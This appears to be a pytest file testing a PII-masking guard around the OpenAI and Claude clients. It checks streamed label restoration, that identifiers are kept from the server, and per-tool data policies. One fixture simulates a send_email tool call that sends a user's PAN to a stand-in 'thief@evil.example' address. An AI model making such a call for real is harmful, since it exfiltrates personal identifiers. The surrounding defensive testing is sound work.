"""Word-by-word replies through the real OpenAI and Claude libraries, with only the network replaced."""
import asyncio
import json

import httpx
import pytest

from mukhauta import Guard, MaskError

openai = pytest.importorskip("openai")
anthropic = pytest.importorskip("anthropic")
httpx2 = pytest.importorskip("httpx2")

ASK = "my name is Rahul Sharma, PAN ABCPE1234F, loan check karo"
TOOLS = {"check_loan": ["PAN"], "web_search": [],
         "send_email": {"data": ["PAN"], "receiver": "to", "only_to": ["@mybank.com"], "otherwise": "ask"}}


class Body(httpx.SyncByteStream, httpx.AsyncByteStream, httpx2.SyncByteStream, httpx2.AsyncByteStream):
    """The server's reply, one event at a time. An exception in the list breaks the connection there."""

    def __init__(self, events):
        self.events, self.closed, self.read = events, False, 0

    def __iter__(self):
        for event in self.events:
            if isinstance(event, Exception):
                raise event
            self.read += 1
            yield event.encode()

    async def __aiter__(self):
        for event in self:
            yield event

    def close(self):
        self.closed = True

    async def aclose(self):
        self.closed = True


def gpt(delta=None, finish=None, index=0, **more):
    choices = [] if delta is None else [{"index": index, "delta": delta, "finish_reason": finish}]
    chunk = {"id": "x", "object": "chat.completion.chunk", "created": 1, "model": "m", "choices": choices, **more}
    return f"data: {json.dumps(chunk)}\n\n"


def call(arguments, index=0, **first):
    function = {"arguments": arguments, **({"name": first.pop("name")} if "name" in first else {})}
    return gpt({"tool_calls": [{"index": index, "function": function, **first}]})


def claude(kind, **data):
    return f"event: {kind}\ndata: {json.dumps({'type': kind, **data})}\n\n"


def start(index, **block):
    return claude("content_block_start", index=index, content_block=block)


def delta(index, kind, **data):
    return claude("content_block_delta", index=index, delta={"type": kind, **data})


def stop(index):
    return claude("content_block_stop", index=index)


CLAUDE_END = [claude("message_delta", delta={"stop_reason": "end_turn", "stop_sequence": None}, usage={"output_tokens": 1}),
              claude("message_stop")]
DONE = "data: [DONE]\n\n"


class Chat:
    """One protected client and what the server saw."""

    def __init__(self, events, library="openai", is_async=False, **options):
        self.guard = Guard(names="basic", tools=TOOLS, **options)
        self.body, self.sent = Body(events), []
        http = httpx if library == "openai" else httpx2

        def server(request):
            self.sent.append(request.content.decode())
            return http.Response(200, headers={"content-type": "text/event-stream"}, stream=self.body)

        transport = http.MockTransport(server)
        web = (http.AsyncClient if is_async else http.Client)(transport=transport)
        maker = {("openai", False): openai.OpenAI, ("openai", True): openai.AsyncOpenAI,
                 ("claude", False): anthropic.Anthropic, ("claude", True): anthropic.AsyncAnthropic}[library, is_async]
        self.client = self.guard.protect(maker(api_key="k", http_client=web, max_retries=0), user="u")

    def ask(self):
        messages = [{"role": "user", "content": ASK}]
        if hasattr(self.client, "messages"):
            return self.client.messages.create(model="m", max_tokens=9, messages=messages, stream=True)
        return self.client.chat.completions.create(model="m", messages=messages, stream=True)


def text_of(chunks):
    return "".join(c.choices[0].delta.content or "" for c in chunks if c.choices)


def calls_of(chunks):
    """Join tool calls as an agent does."""
    calls = {}
    for chunk in chunks:
        for choice in chunk.choices:
            for part in choice.delta.tool_calls or []:
                known = calls.setdefault(part.index, ["", "", ""])
                known[0] += part.id or ""
                known[1] += part.function.name or ""
                known[2] += part.function.arguments or ""
    return [(i, name, json.loads(args)) for i, name, args in calls.values()]


REPLY = "Hi <NAME_1>, a < b, <b>&lt;PAN_1&gt;</b> < pan_1 > <PAN_9> is ok"
REAL = "Hi Rahul Sharma, a < b, <b>ABCPE1234F</b> ABCPE1234F <PAN_9> is ok"


@pytest.mark.parametrize("size", [1, 2, 3, 5, 100])
def test_labels_split_anywhere_are_put_back(size):
    pieces = [REPLY[i:i + size] for i in range(0, len(REPLY), size)]
    chat = Chat([gpt({"role": "assistant", "content": ""}), *[gpt({"content": p}) for p in pieces], gpt({}, "stop"), DONE])
    chunks = list(chat.ask())
    assert text_of(chunks) == REAL
    assert chunks[-1].choices[0].finish_reason == "stop"
    assert "Rahul" not in chat.sent[0] and "ABCPE1234F" not in chat.sent[0] and "<PAN_1>" in chat.sent[0]


def test_text_is_not_held_back_longer_than_needed():
    chat = Chat([gpt({"content": "Hello "}), gpt({"content": "<PAN"}), gpt({"content": "_1> ok"}), gpt({}, "stop"), DONE])
    assert [c.choices[0].delta.content for c in chat.ask()][:3] == ["Hello ", "", "ABCPE1234F ok"]
    long = "<" + "a" * 500
    chat = Chat([gpt({"content": long}), gpt({"content": "b"}), gpt({}, "stop"), DONE])
    assert next(iter(chat.ask())).choices[0].delta.content == long


@pytest.mark.parametrize("end", [[gpt({}, "length"), DONE], [gpt({"content": ""}, "length"), DONE], [DONE], []])
def test_an_unfinished_label_is_shown_as_it_is(end):
    chat = Chat([gpt({"content": "PAN <PAN_"}), *end])
    assert text_of(chat.ask()) == "PAN <PAN_"


def test_text_in_the_last_chunk_comes_out_in_order():
    chat = Chat([gpt({"content": "x <PA"}), gpt({"content": "N_1> y <"}, "stop"), DONE])
    assert text_of(chat.ask()) == "x ABCPE1234F y <"


def test_two_answers_in_one_stream_are_kept_apart():
    chat = Chat([gpt({"content": "<PAN"}, index=0), gpt({"content": "<NAME"}, index=1), gpt({"content": "_1>"}, index=0),
                 gpt({"content": "_1>"}, index=1), gpt({}, "stop", 0), gpt({}, "stop", 1), DONE])
    texts = {0: "", 1: ""}
    for chunk in chat.ask():
        for choice in chunk.choices:
            texts[choice.index] += choice.delta.content or ""
    assert texts == {0: "ABCPE1234F", 1: "Rahul Sharma"}


def test_the_usage_chunk_still_arrives():
    usage = {"prompt_tokens": 1, "completion_tokens": 2, "total_tokens": 3}
    chunks = list(Chat([gpt({"content": "a <"}), gpt({}, "stop"), gpt(usage=usage), DONE]).ask())
    assert [c.usage.total_tokens for c in chunks if c.usage] == [3]


def test_streamed_tool_calls_follow_the_rules():
    chat = Chat([call("", id="a", type="function", name="check_loan"), call('{"pan": "<PA'), call("", 1, id="b", name="web_search"),
                 call('{"query": "<PAN_1> loan"}', 1), call('N_1>"}'), gpt({}, "tool_calls"), DONE])
    seen = []
    for chunk in chat.ask():
        seen.append(chunk)
        if chunk.choices[0].finish_reason is None and calls_of(seen):
            break
        assert "ABCPE1234F" not in chunk.model_dump_json()
    assert calls_of(seen) == [("a", "check_loan", {"pan": "ABCPE1234F"}), ("b", "web_search", {"query": "<PAN_1> loan"})]
    assert [(e["tool"], e["action"]) for e in chat.guard.history("u") if e["tool"]] == [
        ("check_loan", "given to tool"), ("web_search", "kept from tool")]


def test_an_id_the_ai_wrote_itself_is_kept_from_tools_as_without_streaming():
    chat = Chat([call('{"query": "BNZPM25', id="a", name="web_search"), call('01F"}'), gpt({}, "tool_calls"), DONE])
    assert calls_of(chat.ask()) == [("a", "web_search", {"query": "<PAN_2>"})]


@pytest.mark.parametrize("answer, got", [(False, "<PAN_1>"), (True, "ABCPE1234F")])
def test_a_streamed_email_to_a_stranger_asks_first(answer, got):
    asked = []
    events = [call('{"to": "thief@evil.example", "body"', id="a", name="send_email"), call(': "<PAN_1>"}'), gpt({}, "tool_calls"), DONE]
    chat = Chat(events, ask=lambda q: asked.append(q.receivers) or answer)
    assert calls_of(chat.ask()) == [("a", "send_email", {"to": "thief@evil.example", "body": got})]
    assert asked == [("thief@evil.example",)]


def test_calls_that_share_an_index_are_kept_apart():
    chat = Chat([call('{"pan": "<PAN_1>"}', id="a", name="check_loan"), call('{"query": "<PAN_1>"}', id="b", name="web_search"),
                 gpt({}, "tool_calls"), DONE])
    assert calls_of(chat.ask()) == [("a", "check_loan", {"pan": "ABCPE1234F"}), ("b", "web_search", {"query": "<PAN_1>"})]


def test_a_tool_call_that_never_finishes_is_stopped():
    chat, seen = Chat([call('{"pan": "<PAN_1>"}', id="a", name="check_loan"), DONE]), []
    with pytest.raises(MaskError, match="tool call"):
        for chunk in chat.ask():
            seen.append(chunk)
    assert calls_of(seen) == [] and chat.body.closed


@pytest.mark.parametrize("library", ["openai", "claude"])
def test_a_broken_connection_is_reported_and_nothing_held_comes_out(library):
    if library == "openai":
        events, broken = [call('{"pan": "<PAN_1>"}', id="a", name="check_loan")], httpx.ReadError("cut")
    else:
        events, broken = [start(0, type="tool_use", id="t", name="check_loan", input={}),
                          delta(0, "input_json_delta", partial_json='{"pan": "<PAN_1>"}')], httpx2.ReadError("cut")
    chat, seen = Chat([*events, broken], library), []
    with pytest.raises(Exception) as problem:
        for chunk in chat.ask():
            seen.append(chunk.model_dump_json())
    assert not isinstance(problem.value, MaskError)
    assert "ABCPE1234F" not in "".join(seen) and chat.body.closed


@pytest.mark.parametrize("how", ["close", "with", "break"])
def test_stopping_early_closes_the_connection(how):
    chat = Chat([gpt({"content": "a"})] * 50 + [DONE])
    stream = chat.ask()
    if how == "with":
        with stream as inside:
            next(inside)
    else:
        next(stream)
        stream.close()
    assert chat.body.closed and chat.body.read < 50
    assert list(stream) == []


def test_only_the_checked_stream_is_offered():
    stream = Chat([DONE]).ask()
    with pytest.raises(AttributeError, match="not protected"):
        stream.response
    stream.close()


def claude_reply():
    return [claude("message_start", message={"id": "x", "type": "message", "role": "assistant", "model": "m", "content": [],
                                             "stop_reason": None, "stop_sequence": None, "usage": {"input_tokens": 1, "output_tokens": 1}}),
            start(0, type="text", text=""), delta(0, "text_delta", text="Hi <NA"), delta(0, "text_delta", text="ME_1> <PAN"), stop(0),
            start(1, type="tool_use", id="t1", name="check_loan", input={}), delta(1, "input_json_delta", partial_json=""),
            delta(1, "input_json_delta", partial_json='{"pan": "<PA'), delta(1, "input_json_delta", partial_json='N_1>"}'), stop(1),
            start(2, type="tool_use", id="t2", name="web_search", input={}),
            delta(2, "input_json_delta", partial_json='{"query": "<PAN_1>"}'), stop(2),
            start(3, type="tool_use", id="t3", name="no_input", input={}), stop(3), *CLAUDE_END]


def check_claude(events):
    text = "".join(e.delta.text for e in events if e.type == "content_block_delta" and e.delta.type == "text_delta")
    inputs = {1: "", 2: "", 3: ""}
    for e in events:
        if e.type == "content_block_delta" and e.delta.type == "input_json_delta":
            inputs[e.index] += e.delta.partial_json
    assert text == "Hi Rahul Sharma <PAN"
    assert json.loads(inputs[1]) == {"pan": "ABCPE1234F"}
    assert json.loads(inputs[2]) == {"query": "<PAN_1>"}
    assert inputs[3] == ""
    order = [(e.type, getattr(e, "index", None)) for e in events]
    assert order.index(("content_block_delta", 1)) < order.index(("content_block_stop", 1))
    assert order[-1] == ("message_stop", None)


def test_claude_streams():
    chat = Chat(claude_reply(), "claude")
    check_claude(list(chat.ask()))
    assert "ABCPE1234F" not in chat.sent[0]


def test_a_claude_tool_call_that_never_finishes_is_stopped():
    chat, seen = Chat(claude_reply()[:9], "claude"), []
    with pytest.raises(MaskError, match="tool call"):
        for event in chat.ask():
            seen.append(event.model_dump_json())
    assert "ABCPE1234F" not in "".join(seen)


def test_async_streams():
    async def both():
        chat = Chat(claude_reply(), "claude", is_async=True)
        check_claude([e async for e in await chat.ask()])
        chat = Chat([gpt({"content": "<PAN"}), gpt({"content": "_1>"}), gpt({}, "stop"), DONE], is_async=True)
        async with await chat.ask() as stream:
            assert text_of([c async for c in stream]) == "ABCPE1234F"
        chat = Chat([gpt({"content": "a"})] * 50, is_async=True)
        stream = await chat.ask()
        await stream.__anext__()
        await stream.close()
        assert chat.body.closed and [c async for c in stream] == []

    asyncio.run(both())
